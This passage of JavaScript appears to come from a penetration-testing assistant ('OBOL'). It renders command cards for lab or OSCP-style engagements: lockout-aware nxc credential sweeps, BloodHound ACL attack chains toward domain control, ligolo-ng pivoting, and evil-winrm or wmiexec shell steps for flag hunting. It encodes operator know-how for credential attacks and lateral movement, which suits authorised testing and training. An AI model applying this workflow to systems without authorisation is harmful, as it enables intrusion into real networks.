    var explicitCredSelRows = _hasManualUntestedCredSel(eng, cardTargetIp);
    var isIndividualCredRows = !!(nsSel.individualCredFocus && (!cardTargetIp || !nsSel.individualCredTarget || nsSel.individualCredTarget === cardTargetIp));
    var batchHasMultiCmds = !!(massSweep && ((massSweep.cmdCount || 0) >= 2 || (massSweep.command && massSweep.command.indexOf(' ; ') >= 0)));
    var hasBatchLead = !!(massSweep && massSweep.command && !isIndividualCredRows && (nsSel.batchSelected || (!nsSel.userCmd && (!explicitCredSelRows || batchHasMultiCmds))));
    if (massSweep && massSweep.command) {
      var batchCmdStr = String(massSweep.command);
      var batchRan = OBOL.command && OBOL.command.commandWasRun ? OBOL.command.commandWasRun(batchCmdStr, acts, params, cardTargetIp) : false;
      var batchNote = 'PREFERRED (Batch Credential Sweep): Tests all ' + massSweep.creds.length + ' untested credential' + (massSweep.creds.length === 1 ? '' : 's') + ' across ' + massSweep.targetIps.join(', ') + ' in one pass.'
        + (massSweep.lockoutSafeMode ? (' (Lockout Threshold: ' + massSweep.lockoutThreshold + ' - Safe SMB-First Mode)') : '')
        + ((massSweep.lockoutPausedCreds && massSweep.lockoutPausedCreds.length) ? (' Domain probes paused to prevent lockout at threshold ' + massSweep.lockoutThreshold + ' for: ' + massSweep.lockoutPausedCreds.join(', ') + '.') : '');
      var batchRowHtml = '<div class="ns-cmd' + (hasBatchLead ? ' active' : '') + '"'
        + ' tabindex="0" role="group" aria-label="Command 1, remote (Batch Sweep)"'
        + ' data-cmd-index="batch" data-locus="remote"'
        + ' data-cmd="' + U.attr(batchCmdStr) + '">'
        + '<div class="ns-cmd-line">'
        + '<span class="ns-cmd-trail">'
        + '<button type="button" class="btn-copy ns-cmd-copy" data-copy="' + U.attr(batchCmdStr) + '" title="Copy command" aria-label="Copy command">' + OBOL.ic('copy') + '</button></span>'
        + '<code class="cmd-run-code">' + esc(batchCmdStr) + '</code></div>'
        + '<div class="ns-cmd-note">' + fmtNote(batchNote) + '</div>'
        + '</div>';
      var batchItemObj = {
        index: -1,
        locus: 'remote',
        execLocus: 'remote',
        tool: 'nxc',
        runStr: batchCmdStr,
        hidden: false,
        isLead: hasBatchLead,
        ran: batchRan,
        alt: false,
        html: batchRowHtml
      };
      items.push(batchItemObj);
      seenCmdKeys[_cmdDedupKey('remote', batchCmdStr)] = batchItemObj;
    }
    var bhHopBanner = '';
    if (action && action.id === 'nmap-fast-open-ports' && facts && typeof facts.values === 'function') {
      var omittedDegVal = (facts.values('scan.nmap.degraded') || []).find(function (dv) {
        return dv && !dv.quickRecovered && dv.reason === 'omitted-with-open-flag';
      });
      if (omittedDegVal) {
        var degHostLabel = cardTargetIp || (facts.context && facts.context.target) || 'this target';
        bhHopBanner = '<div class="ns-flag-proof-callout" role="note" data-nmap-omitted-banner="1">'
          + '<div class="ns-flag-proof-badge">NMAP --OPEN OMITTED HOST</div>'
          + '<div class="ns-flag-proof-title">Nmap <code>--open</code> Hid <code>' + esc(degHostLabel) + '</code> With 0 Open Ports</div>'
          + '<div class="ns-flag-proof-sub">High-rate <code>--open</code> sweeps omit any target that drops packets or reports 0 open ports. Run <strong>Reliable Retry (No --open)</strong> below at <code>--min-rate 1500</code> without <code>--open</code> so Nmap prints explicit port states or recovers missed open ports.</div>'
          + '</div>';
      }
    }
    if (facts && facts.has('ad.attack_paths') && (action.id === 'bloodyad-acl' || action.id === 'ad-acl-abuse')) {
      var apList = facts.values('ad.attack_paths') || [];
      var pHops = (apList[0] && Array.isArray(apList[0].path)) ? apList[0].path : [];
      var joinedGroups = {};
      (facts.values('ad.group_joined') || []).forEach(function (jv) {
        if (jv && jv.group) joinedGroups[String(jv.group).split('@')[0].trim().toLowerCase()] = 1;
      });
      var hasDcsync = facts.has('ad.control_paths') || facts.has('ad.domain_control') || facts.has('loot.ntds');
      var hopPills = [], stepN = 0, currentMarked = false;
      pHops.forEach(function (h) {
        if (!h || /^memberof$/i.test(String(h.edge || ''))) return;
        stepN++;
        var hTo = String(h.to || '').split('@')[0].trim();
        var isGrp = /group/i.test(String(h.to_kind || '')) || /^add(?:member|self)$/i.test(String(h.edge || ''));
        if (!isGrp && !h.to_kind && !/^getchanges/i.test(String(h.edge || ''))) {
          var domPart = String(h.to || '').indexOf('@') >= 0 ? String(h.to || '').split('@')[1].trim() : '';
          if ((!domPart || hTo.toLowerCase() !== domPart.toLowerCase()) && hTo.indexOf('.') < 0) isGrp = true;
        }
        var done = isGrp ? !!joinedGroups[hTo.toLowerCase()] : hasDcsync;
        var statusTag = done ? 'Done' : (!currentMarked ? (currentMarked = true, '→ Run Now') : 'Next');
        var badgeStyle = done
          ? 'background:rgba(46,160,67,0.16);color:#3fb950;border:1px solid rgba(46,160,67,0.4);'
          : (statusTag === '→ Run Now'
            ? 'background:rgba(56,139,253,0.16);color:#58a6ff;border:1px solid rgba(56,139,253,0.45);'
            : 'background:rgba(139,148,158,0.12);color:#8b949e;border:1px solid rgba(139,148,158,0.3);');
        hopPills.push('<span class="bh-hop-pill" style="display:inline-flex;align-items:center;gap:6px;padding:3px 8px;border-radius:4px;font-size:12px;' + badgeStyle + '">'
          + '<b>Step ' + stepN + ':</b> ' + esc(h.edge) + ' → <code>' + esc(hTo) + '</code> <span>(' + (done ? OBOL.ic('check') + ' ' : '') + statusTag + ')</span></span>');
      });
      if (hopPills.length) {
        bhHopBanner = '<div class="bh-path-banner" style="margin:0 0 8px 0;padding:8px 10px;border-radius:6px;background:rgba(56,139,253,0.06);border:1px solid rgba(56,139,253,0.22);display:flex;flex-wrap:wrap;align-items:center;gap:8px">'
          + '<span style="font-size:11px;font-weight:600;text-transform:uppercase;letter-spacing:0.04em;opacity:0.8">BloodHound ACL Chain:</span>'
          + hopPills.join('<span class="ns-arrow" style="opacity:0.6">→</span>')
          + '</div>';
      }
    }
    var isStepper = isStepperForLocus(action, selLocus);
    var dirs = OBOL.workspace ? OBOL.workspace.tokens(eng) : {};
    var openDrawers = (eng.ui && eng.ui.openDrawers) || {};
    var isFlagHuntCardCheck = !!(OBOL.pack && OBOL.pack.isFlagHuntAction && OBOL.pack.isFlagHuntAction(action));
    var isRootFlagCardCheck = !!(action && (action.id === 'flag-hunt-root-windows' || action.id === 'flag-hunt-root-linux'));
    var seenExecLoci = {};
    if (!isStepper && !isFlagHuntCardCheck) {
      (action.commands || []).forEach(function (c0) {
        if (!c0 || (spansBoth && OBOL.pack.commandLocus(c0) !== selLocus)) return;
        var cf0 = facts && facts.forAction ? facts.forAction(action, c0) : facts;
        if (action.eligible && cf0 && !action.eligible(cf0)) return;
        if (OBOL.pack.commandIsEligible && !OBOL.pack.commandIsEligible(c0, cf0, action)) return;
        var ex0 = (OBOL.pack && OBOL.pack.commandExecutionLocus) ? OBOL.pack.commandExecutionLocus(c0) : OBOL.pack.commandLocus(c0);
        seenExecLoci[ex0] = 1;
      });
    }
    var hasMixedExecLocus = Object.keys(seenExecLoci).length > 1;
    function nsDrawerHtml(suffix, lbl, innerHtml, hasActiveChild, extraCls) {
      var dKey = (action.id || 'move') + ':' + (cardTargetIp || 'host') + ':' + suffix;
      var isOpen = !!(hasActiveChild || openDrawers[dKey]);
      return '<details class="ns-more-ways' + (extraCls ? (' ' + extraCls) : '') + '" data-drawer-key="' + esc(dKey) + '"' + (isOpen ? ' open' : '') + '>'
        + '<summary class="ns-chip-more-ways">' + esc(lbl) + '</summary>'
        + '<div class="ns-alt-cmds">' + innerHtml + '</div>'
        + '</details>';
    }
    var locusStep = {};
    var seqGlobalStep = 0;
    var needsFreshAdminLogon = !!(action && action.id === 'flag-hunt-root-windows' && OBOL.pack && OBOL.pack.needsPostPromotionAdminLogon && OBOL.pack.needsPostPromotionAdminLogon(facts, eng, cardTargetIp));
    (action.commands || []).forEach(function (cmdObj, i) {
      var commandFacts = facts && facts.forAction ? facts.forAction(action, cmdObj) : facts;
      if (action.eligible && commandFacts && !action.eligible(commandFacts)) {
        var unavailableLocus = OBOL.pack.commandLocus(cmdObj);
        unavailableVariants[(unavailableLocus === 'onhost' ? 'On-Host' : 'Remote') + ': ' + action.unmet(commandFacts)] = true;
        return;
      }
      // A command that has done its job drops out: a run-once probe (the switchless null-session check)
      // disappears once the fact it was there to prove is held, so you never re-run a question you answered.
      // Exception: on flag-hunt cards, keep the Step 1 shell-launching command (evil-winrm / wmiexec / ssh)
      // visible so the operator always has the command to open/re-open the host session alongside Step 2.
      var isAuthoredMethod = !!(cmdObj && cmdObj.method);
      var isCmdSettled = OBOL.pack.commandSettled(cmdObj, commandFacts);
      var isFlagLauncherKeep = !!(OBOL.pack && OBOL.pack.isFlagHuntAction && OBOL.pack.isFlagHuntAction(action)
        && OBOL.pack.commandLocus(cmdObj) === 'onhost'
        && OBOL.pack.commandExecutionLocus && OBOL.pack.commandExecutionLocus(cmdObj) === 'remote');
      if (needsFreshAdminLogon && isFlagLauncherKeep) {
        isCmdSettled = false;
      }
      if (!isFlagLauncherKeep && isCmdSettled && !isAuthoredMethod && !isGuidedStepperMove(action)) return;
      if (OBOL.pack.commandIsEligible && !OBOL.pack.commandIsEligible(cmdObj, commandFacts, action)) {
        if (action.id === 'flag-hunt-windows' && cmdObj.requires_admin && !spansBoth) {
          gatedNeeds['administrative access (to spawn an on-host WMI/PsExec shell when WinRM 5985 & RDP 3389 are closed)'] = 1;
        }
        return;
      }
      var v = filled[i] || {};
      if (v.blocked) {
        items.push({ index: i, locus: OBOL.pack.commandLocus(cmdObj), hidden: false, isLead: i === selIdx, ran: false, alt: !!cmdObj.alt, html: '<div class="cmd-note" role="status">' + esc((v.errors || []).join(' ')) + '</div>' });
        return;
      }
      // A command whose time has not come drops out too: it still needs an EARNED fact (base DN, domain, a
      // credential) the operator has not proven yet. Keep method_step > 1 when staged_b64 is its only unmet gate.
      var gates = cmdUnmetGates(v);
      var onlyStagedB64Gate = !!(isAuthoredMethod && cmdObj && (cmdObj.method_step > 1 || cmdObj.method === 'inband' || cmdObj.method === 'b64') && gates.length > 0 && gates.every(function (t) { return t === 'staged_b64'; }));
      if (gates.length && !onlyStagedB64Gate) {
        gates.forEach(function (t) { gatedNeeds[GATE_LABEL[t] || t] = 1; });
        return;
      }
      var locus = OBOL.pack.commandLocus(cmdObj);
      var hidden = spansBoth && locus !== selLocus;
      if (v.filled) {
        var dedupKey = _cmdDedupKey(locus, v.filled) + (isAuthoredMethod ? ('|' + cmdObj.method) : '');
        if (seenCmdKeys[dedupKey]) {
          if (i === selIdx) {
            var prev = seenCmdKeys[dedupKey];
            prev.isLead = true;
            prev.html = prev.html.replace('class="ns-cmd"', 'class="ns-cmd active"');
          }
          return;
        }
      }
      var stepNum = isStepper
        ? (!cmdObj.alt ? (++seqGlobalStep) : '+')
        : (locusStep[locus] = (locusStep[locus] || 0) + 1);
      var curEpoch = (OBOL.pack && OBOL.pack.accessEpoch && facts) ? OBOL.pack.accessEpoch(facts) : '';
      var rowCheckFn = ((isStepper || (cmdObj && cmdObj.method_step >= 1)) && OBOL.command && OBOL.command.commandRanExactOrSig)
        ? OBOL.command.commandRanExactOrSig
        : OBOL.command.commandWasRun;
      var stagedUploadDone = isStepper && /^upload\s+.*\bagent\.exe\b/i.test(v.filled || v.run || '')
        && OBOL.pack && OBOL.pack.isToolStagedOnHost
        && OBOL.pack.isToolStagedOnHost({ key: 'ligolo_agent_win', file: 'agent.exe' }, commandFacts, { factsOnly: true });
      var agentJoinedDone = isStepper && action && (action.id === 'pivot-ligolo' || action.id === 'ligolo-tunnel-pivot')
        && /\bagent(?:\.exe)?\b[^\n]*-connect\b/i.test(v.filled || v.run || '')
        && acts.some(function (a) {
          if (!a) return false;
          var aTgt = a.target || (/^host:/.test(a.scope || '') ? a.scope.slice(5) : '');
          if (cardTargetIp && aTgt && aTgt !== cardTargetIp) return false;
          return /\bAgent joined\b/i.test(String(a.output || a.stdout || ''));
        });
      var ran = isCmdSettled || stagedUploadDone || agentJoinedDone || rowCheckFn(v.filled || v.run, acts, params, cardTargetIp, curEpoch) || cmdWasTriedInEpoch(action, cmdObj, v, eng, curEpoch, cardTargetIp);
      if ((needsFreshAdminLogon || (isRootFlagCardCheck && !isCmdSettled)) && isFlagLauncherKeep) {
        ran = false;
      }
      var unfilled = OBOL.command.unfilledTokens(v.filled || '');
      var defToks = (v && Array.isArray(v.defaultedTokens))
        ? v.defaultedTokens.filter(function (t) { return FILL_LABEL[t] && unfilled.indexOf(t) < 0; })
        : [];
      var fillable = unfilled.concat(defToks).filter(function (t) { return !DERIVED_TOKENS[t]; });
      var defMap = (v && v.defaultValues) || {};
      var fillRow = fillable.length
        ? '<div class="cmd-fill-row">' + fillable.map(function (t) {
            return '<label class="cmd-fill-lbl"><span>' + esc(FILL_LABEL[t] || t) + '</span>'
              + '<input class="cmd-fill" data-tok="' + esc(t) + '"' + (defMap[t] != null ? (' data-def="' + U.attr(defMap[t]) + '"') : '') + ' placeholder="' + esc(FILL_PH[t] || defMap[t] || ('value for ' + t)) + '" autocomplete="off" spellcheck="false"></label>';
          }).join('') + '</div>' : '';
      var step = (action.sequence && isStepper) ? ('<span class="ns-cmd-step">' + stepNum + '</span>') : '';
      var allMKey = (action.id || 'move') + ':' + (cardTargetIp || 'host') + ':methods-all';
      var suppressInlineRan = !!(isStepper || isAuthoredMethod || isFlagHuntCardCheck || (!openDrawers[allMKey] && (action.commands || []).length > 1));
      var ranTag = (ran && !suppressInlineRan) ? '<span class="ns-cmd-ran" title="OBOL saw this in your run ledger">Ran</span>' : '';
      var reqStagedList = (locus === 'onhost' && !isStepper && OBOL.pack)
        ? (typeof OBOL.pack.requiredStagedTools === 'function'
          ? OBOL.pack.requiredStagedTools(cmdObj, commandFacts)
          : (typeof OBOL.pack.requiredStagedTool === 'function' && OBOL.pack.requiredStagedTool(cmdObj, commandFacts) ? [OBOL.pack.requiredStagedTool(cmdObj, commandFacts)] : []))
        : [];
      var missingStagedList = (OBOL.pack && typeof OBOL.pack.isToolStagedOnHost === 'function')
        ? reqStagedList.filter(function (stItem) { return !OBOL.pack.isToolStagedOnHost(stItem, commandFacts); })
        : reqStagedList;
      var stageTag = '';
      if (reqStagedList.length > 0) {
        if (missingStagedList.length === 0) {
          var allStagedNames = reqStagedList.map(function (stItem) { return stItem.file; }).join(' + ');
          stageTag = '<span class="ns-cmd-ran" title="' + U.attr(allStagedNames + ' proven staged on this host') + '">Staged: ' + esc(allStagedNames) + '</span>';
        } else {
          var missingNames = missingStagedList.map(function (stItem) { return stItem.file; }).join(' + ');
          stageTag = '<span class="ns-cmd-ran" style="background:rgba(210,153,34,0.16);color:#d29922;border-color:rgba(210,153,34,0.4)" title="' + U.attr('Requires staging ' + missingNames + ' on the target host first - see Set Up First above') + '">Stage first: ' + esc(missingNames) + '</span>';
        }
      }
      var isLead = !hasBatchLead && (i === selIdx);
      var fn = OBOL.fieldNote ? OBOL.fieldNote(action, i) : null;
      var webNoteText = (v && v.webNote) || (cmdObj && cmdObj.web_note) || '';
      var noteText = webNoteText || (cmdObj && cmdObj.note) || (fn && fn.what) || (fn && fn.land && fn.land[0]) || '';
      if (action && action.id === 'linux-enum' && i === selIdx && _isPartialLinuxEnumForTarget(eng, cardTargetIp)) {
        noteText = 'Partial LinPEAS capture: earlier sweep ended with mixed errors or incomplete output. Re-run or finish with Self-Contained Quick Triage. ' + noteText;
      }
      if (noteText && noteText.indexOf('{{') >= 0) {
        noteText = nsFillCommandNote(noteText, action, cmdObj, commandFacts, eng, params, cardTargetIp, v && v.filled);
      }
      var noteHtml = (webNoteText || ((isStepper || isAuthoredMethod || isFlagHuntCardCheck || isLead || !focusMode) && noteText)) ? ('<div class="ns-cmd-note">' + fmtNote(noteText) + '</div>') : '';
      var socksHtml = v.socksAvailable
        ? ('<div class="ns-socks-bar">'
          + '<span class="ns-socks-badge' + (v.socksWrapped ? ' is-on' : ' is-off') + '">'
          + (v.socksWrapped ? 'Via SOCKS (proxychains4 auto-applied)' : 'SOCKS tunnel active (showing unwrapped command)')
          + '</span>'
          + '<button type="button" class="ns-socks-toggle" data-toggle-socks="' + U.attr(cardTargetIp || params.target || '') + '" aria-pressed="' + (v.socksWrapped ? 'false' : 'true') + '">'
          + (v.socksWrapped ? 'Show Unwrapped' : 'Apply proxychains4')
          + '</button></div>')
        : '';
      var edbHtml = v.edbPatchSummary ? ('<div class="ns-edb-patch-badge">' + esc(v.edbPatchSummary) + '</div>') : '';
      var webTgtHtml = v.webTargetSummary ? ('<div class="ns-web-target-badge">Auto-wired target: <code>' + esc(v.webTargetSummary) + '</code></div>') : '';
      var pHintText = (isLead || isStepper) ? pasteHintForCommand(v, cmdObj, action, params) : '';
      var pasteHintHtml = pHintText ? ('<div class="ns-paste-hint"><strong>What to paste back:</strong> ' + esc(pHintText) + '</div>') : '';
      var isLigoloConsoleStep = isStepper && cmdObj && cmdObj.tool === 'ligolo-ng';
      var isLigoloRouteStep = isStepper && /\bip\s+route\s+(?:add|replace)\b[^\n]*\bdev\s+ligolo\b/i.test(v.filled || v.run || '');
      var consoleCalloutHtml = isLigoloConsoleStep
        ? ('<div class="ns-console-callout" role="note" aria-label="Ligolo console sequence">'
          + '<div class="ns-console-callout-head">'
          + '<span class="ns-console-callout-badge">IN LIGOLO CONSOLE (TERMINAL 1 &middot; ligolo-ng &raquo; prompt)</span>'
          + '<span class="ns-console-callout-title">Activate the Tunnel Session in Your Ligolo Console</span>'
          + '</div>'
          + '<div class="ns-console-callout-steps">'
          + '<span class="ns-console-step"><b>1.</b> Type <code>session</code> + Enter</span>'
          + '<span class="ns-console-arrow">-&gt;</span>'
          + '<span class="ns-console-step"><b>2.</b> Select <code>1</code> + Enter</span>'
          + '<span class="ns-console-arrow">-&gt;</span>'
          + '<span class="ns-console-step"><b>3.</b> Type <code>start</code> + Enter</span>'
          + '</div>'
          + '<div class="ns-console-callout-sub">Once Terminal 1 prints <code>Starting tunnel to ...</code>, paste it below (or click Next Step) to advance to adding the Kali route.</div>'
          + '</div>')
        : (isLigoloRouteStep
          ? ('<div class="ns-console-callout" role="note" aria-label="Normal Kali shell reminder">'
            + '<div class="ns-console-callout-head">'
            + '<span class="ns-console-callout-badge">NORMAL KALI BASH TAB (TERMINAL 2)</span>'
            + '<span class="ns-console-callout-title">Run this command in a normal <code>(kali@kali)</code> bash tab (NOT inside <code>ligolo-ng &raquo;</code>)</span>'
            + '</div>'
            + '</div>')
          : '');
      var bhCalloutHtml = '';
      if (action && action.id === 'bloodhound-collect' && i === 0) {
        var bhColFacts = (commandFacts && commandFacts.byKind) ? commandFacts.byKind('ad.graph.collected') : [];
        var bhZipName = '';
        for (var bhi = 0; bhi < bhColFacts.length; bhi++) {
          var bhVal = bhColFacts[bhi] && bhColFacts[bhi].value;
          if (bhVal && Array.isArray(bhVal.archives) && bhVal.archives[0]) { bhZipName = bhVal.archives[0]; break; }
          if (bhVal && Array.isArray(bhVal.files) && bhVal.files[0]) { bhZipName = bhVal.files[0]; break; }
        }
        var bhStep2Ready = bhColFacts.length > 0;
        bhCalloutHtml = '<div class="ns-bh-upload-callout' + (bhStep2Ready ? ' is-step2-ready' : '') + '" role="region" aria-label="BloodHound Collector Upload">'
          + '<div class="ns-bh-upload-head">'
          + '<span class="ns-bh-upload-badge">' + (bhStep2Ready ? 'STEP 2 OF 2 · READY TO UPLOAD' : '2-STEP GRAPH WORKFLOW') + '</span>'
          + '<span class="ns-bh-upload-title">' + (bhStep2Ready
            ? ('Upload ' + (bhZipName ? ('<code>' + esc(bhZipName) + '</code>') : 'the generated <code>*_bloodhound.zip</code>') + ' to compute shortest attack paths')
            : 'Step 1: Run collector on Kali &amp; paste output · Step 2: Upload the generated ZIP right here') + '</span>'
          + '</div>'
          + '<div class="ns-bh-upload-actions">'
          + '<button type="button" class="btn-primary ns-bh-upload-btn" data-bh-card-upload="1">Upload Collector ZIP / JSON</button>'
          + '<a href="#/domain" class="btn-ghost ns-bh-domain-link">Open Domain Tab &rarr;</a>'
          + '<input type="file" class="bh-card-file-input" accept=".zip,.json" multiple hidden>'
          + '</div>'
          + '</div>';
      }

      var cmdExecLoc = (OBOL.pack && OBOL.pack.commandExecutionLocus) ? OBOL.pack.commandExecutionLocus(cmdObj) : locus;
      var cPrepHtml = (!hidden && !isStepper)
        ? cmdPrepBlock(action, i, cmdObj, v, facts, dirs, selLocus, cardTargetIp)
        : '';
      var hasPrecedingKaliPrep = !!(cPrepHtml && (cPrepHtml.indexOf('prep-locus-kali') >= 0 || cPrepHtml.indexOf('cmd-ligolo-badge') >= 0) && cmdExecLoc === 'onhost');
      var mixedExecBadge = hasPrecedingKaliPrep
        ? ('<span class="ns-seq-badge is-onhost" style="margin-right:6px;flex-shrink:0">RUN ON TARGET SHELL</span>')
        : ((hasMixedExecLocus && !isAuthoredMethod)
          ? ('<span class="ns-seq-badge is-' + esc(cmdExecLoc) + '" style="margin-right:6px;flex-shrink:0">' + (cmdExecLoc === 'remote' ? 'ON KALI' : 'ON TARGET') + '</span>')
          : '');
      var innerRowHtml = '<div class="ns-cmd' + (isLead ? ' active' : '') + (fillable.length ? ' cmd-fillable' : '') + '"'
        + ' tabindex="0" role="group" aria-label="' + U.attr('Command ' + (i + 1) + ', ' + locus) + '"'
        + ' data-cmd-index="' + i + '" data-locus="' + locus + '"' + (hidden ? ' hidden' : '')
        + ' data-cmd="' + U.attr(v.filled || '') + '"'
        + (fillable.length ? ' data-tmpl="' + U.attr(v.fillTmpl || v.filled || '') + '"' : '') + '>'
        + socksHtml + edbHtml + webTgtHtml + consoleCalloutHtml
        + '<div class="ns-cmd-line">'
        + '<span class="ns-cmd-trail">' + stageTag + ranTag
        + '<button type="button" class="btn-copy ns-cmd-copy" data-copy="' + U.attr(v.filled || '') + '" title="Copy command" aria-label="Copy command">' + OBOL.ic('copy') + '</button></span>'
        + step + mixedExecBadge
        + '<code class="cmd-run-code">' + esc(v.filled || '') + '</code></div>'
        + noteHtml + bhCalloutHtml + pasteHintHtml
        + fillRow + missingToolHint(action, v) + '</div>';
      var rowHtml = cPrepHtml ? ('<div class="ns-cmd-group">' + cPrepHtml + innerRowHtml + '</div>') : innerRowHtml;

      var rawFilledOrRun = String((v && v.filled) || (cmdObj && cmdObj.run) || '');
      var itemObj = {
        index: i,
        locus: locus,
        execLocus: cmdExecLoc,
        tool: (OBOL.pack && OBOL.pack.commandTool) ? OBOL.pack.commandTool(cmdObj) : '',
        runStr: rawFilledOrRun,
        hidden: hidden,
        isLead: isLead,
        ran: ran,
        settledStep: !!isCmdSettled,
        stepLocked: onlyStagedB64Gate,
        method: (cmdObj && cmdObj.method) || '',
        rawRun: String((cmdObj && cmdObj.run) || ''),
        methodKey: isAuthoredMethod ? ('m:' + cmdObj.method) : '',
        methodLabel: (cmdObj && cmdObj.method_label) || '',
        methodStep: (cmdObj && cmdObj.method_step) || 1,
        stepLabel: (cmdObj && cmdObj.step_label) || '',
        isLongServer: /\bhttp\.server\b|\bphp\s+-S\b|\bsmbserver\.py\b/i.test(rawFilledOrRun),
        alt: !!cmdObj.alt,
        html: rowHtml
      };
      items.push(itemObj);
      if (v.filled && dedupKey) seenCmdKeys[dedupKey] = itemObj;
    });

    var isFlagHuntCard = !!(OBOL.pack && OBOL.pack.isFlagHuntAction && OBOL.pack.isFlagHuntAction(action));
    var isRootFlagCard = !!(action && (action.id === 'flag-hunt-root-windows' || action.id === 'flag-hunt-root-linux'));
    var hasElevatedFlagPriv = !!(facts && typeof facts.has === 'function' && (facts.has('access.admin') || facts.has('access.system') || facts.has('access.root')));
    var localFlagAlreadyDone = !!(facts && typeof facts.has === 'function' && (facts.has('objective.local_flag') || facts.has('host.system_flag_sweep_complete') || (facts.has('host.user_flag_sweep_empty') && !hasElevatedFlagPriv)));
    function _isLocalOnlyFlagStep(it) {
      var cObj = (action.commands && action.commands[it.index]) || {};
      var sb = cObj.settled_by || [];
      return sb.indexOf('objective.local_flag') >= 0 && sb.indexOf('objective.root_flag') < 0;
    }
    function _isRootOnlyFlagStep(it) {
      var cObj = (action.commands && action.commands[it.index]) || {};
      var sb = cObj.settled_by || [];
      return sb.indexOf('objective.root_flag') >= 0 && sb.indexOf('objective.local_flag') < 0;
    }
    var flagProofBanner = '';
    var pairedStep1 = null, pairedStep2List = [], flagSteps = [];
    if (isFlagHuntCard && selLocus === 'onhost') {
      var noLinuxSshCreds = !!(action && action.id === 'flag-hunt-linux' && facts && typeof facts.has === 'function'
        && (facts.has('foothold.linux') || facts.has('access.shell'))
        && !facts.has('ssh.authenticated') && !facts.has('loot.ssh_key')
        && !facts.has('credential.ssh_key') && !facts.has('credential.available'));
      var visOnhostItems = items.filter(function (it) {
        if (it.hidden || it.locus !== 'onhost') return false;
        if (noLinuxSshCreds && it.execLocus === 'remote' && (it.tool === 'ssh' || /\bssh\b/i.test(it.runStr || ''))) return false;
        return true;
      });
      pairedStep1 = visOnhostItems.filter(function (it) { return it.execLocus === 'remote' && it.index === selIdx; })[0]
        || visOnhostItems.filter(function (it) { return it.execLocus === 'remote' && it.isLead; })[0]
        || visOnhostItems.filter(function (it) { return it.execLocus === 'remote' && !it.ran; })[0]
        || visOnhostItems.filter(function (it) { return it.execLocus === 'remote'; })[0] || null;
      pairedStep2List = visOnhostItems.filter(function (it) { return it.execLocus === 'onhost' && !it.alt && it.tool !== 'nc'; });
      var flagTargetSteps = pairedStep2List.slice();
      // Prefer ungated direct-path flag reads (cat/type <located_path>) over generic find/for sweeps for each flag slot
      visOnhostItems.forEach(function (it) {
        if (!it.alt || it.execLocus !== 'onhost') return;
        if (!/\b(?:cat|type)\b/i.test(it.runStr) || /\b(?:find|for\s+\/f)\b/i.test(it.runStr)) return;
        var cObjPin = (action.commands && action.commands[it.index]) || {};
        var sbPin = cObjPin.settled_by || [];
        var pinRoot = sbPin.indexOf('objective.root_flag') >= 0 && sbPin.indexOf('objective.local_flag') < 0;
        var pinLocal = sbPin.indexOf('objective.local_flag') >= 0 && sbPin.indexOf('objective.root_flag') < 0;
        if (!pinRoot && !pinLocal) return;
        for (var fpi = 0; fpi < flagTargetSteps.length; fpi++) {
          var exCmd = (action.commands && action.commands[flagTargetSteps[fpi].index]) || {};
          var exSb = exCmd.settled_by || [];
          if ((pinRoot && exSb.indexOf('objective.root_flag') >= 0) || (pinLocal && exSb.indexOf('objective.local_flag') >= 0)) {
            if (it.index === selIdx || flagTargetSteps[fpi].index !== selIdx) {
              flagTargetSteps[fpi] = it;
            }
            break;
          }
        }
      });
      var userPickedThisFlagCmd = !!(nsSel && nsSel.id === action.id && nsSel.userCmd);
      var selFlagItem = userPickedThisFlagCmd
        ? (visOnhostItems.filter(function (it) { return it.index === selIdx && it.execLocus === 'onhost'; })[0] || null)
        : null;
      if (selFlagItem && flagTargetSteps.indexOf(selFlagItem) < 0) {
        flagTargetSteps.push(selFlagItem);
      }
      if (isRootFlagCard) {
        if (localFlagAlreadyDone) {
          flagTargetSteps = flagTargetSteps.filter(function (it) {
            if (userPickedThisFlagCmd && it.index === selIdx) return true;
            return !_isLocalOnlyFlagStep(it);
          });
        } else {
          flagTargetSteps = flagTargetSteps.map(function (it, pos) { return { it: it, pos: pos }; }).sort(function (a, b) {
            var ar = _isLocalOnlyFlagStep(a.it) ? 0 : (_isRootOnlyFlagStep(a.it) ? 1 : 2);
            var br = _isLocalOnlyFlagStep(b.it) ? 0 : (_isRootOnlyFlagStep(b.it) ? 1 : 2);
            return ar !== br ? (ar - br) : (a.pos - b.pos);
          }).map(function (w) { return w.it; });
        }
      }
      if (pairedStep1 && flagTargetSteps.length) {
        var promoNote = needsFreshAdminLogon
          ? '<div class="ns-flag-proof-sub" style="margin-top:6px;font-weight:600;color:#e3b341">Group membership takes effect on a new logon token - exit your existing shell or open a fresh session with Step 1 before running Step 2.</div>'
          : '';
        flagProofBanner = '<div class="ns-flag-proof-callout">'
          + '<div class="ns-flag-proof-badge">OSCP / OFFSEC PROOF READY</div>'
          + '<div class="ns-flag-proof-title">' + (isRootFlagCard ? 'Admin Access Confirmed - Get On Host to Screenshot Your Flag Proof' : 'Interactive Shell Ready - Get On Host to Screenshot Your Flag Proof') + '</div>'
          + '<div class="ns-flag-proof-sub">Proven facts confirm access on this host. For OffSec / OSCP compliance, run Step 1 from Kali to open an interactive shell on the box, then run the on-host step(s) inside that session to screenshot <code>whoami</code>, <code>hostname</code>, <code>ipconfig</code>, and each flag in its own clean frame.</div>'
          + promoNote
          + '</div>';
      } else if (action && action.id === 'flag-hunt-root-windows' && !pairedStep1 && flagTargetSteps.length
          && facts && typeof facts.has === 'function'
          && facts.has('access.admin') && !facts.has('access.system')
          && (facts.has('port:5986') || facts.has('port:5985') || facts.has('port:3389') || facts.has('winrm.reachable') || facts.has('rdp.reachable'))
          && !((params && (params.username || params.user)) && (params.password || params.nthash))) {
        flagProofBanner = '<div class="ns-cmd-note" role="status" style="margin-bottom:8px">'
          + 'Remote Step 1 login commands unlock once an admin credential is selected or added in the left rail or Operator Deck.'
          + '</div>';
      }
      if (flagTargetSteps.length) {
        flagSteps = (pairedStep1 ? [pairedStep1] : []).concat(flagTargetSteps);
      }
    }

    var rows = '';
    var stepperItems = spansBoth ? items.filter(function (it) { return !it.hidden; }) : items;
    if (isStepper && stepperItems.length) {
      var seqItems = sortSeqByOrder(action, stepperItems.filter(function (it) { return !it.alt; }), function (it) { return it.index; });
      if (!seqItems.length) seqItems = sortSeqByOrder(action, stepperItems.slice(), function (it) { return it.index; });
      var seqAlts = stepperItems.filter(function (it) { return it.alt; });
      var activeStep = seqItems.filter(function (it) { return it.index === selIdx; })[0]
        || stepperItems.filter(function (it) { return it.index === selIdx; })[0]
        || seqItems.filter(function (it) { return !it.ran; })[0]
        || seqItems[0];
      var activePos = seqItems.indexOf(activeStep);
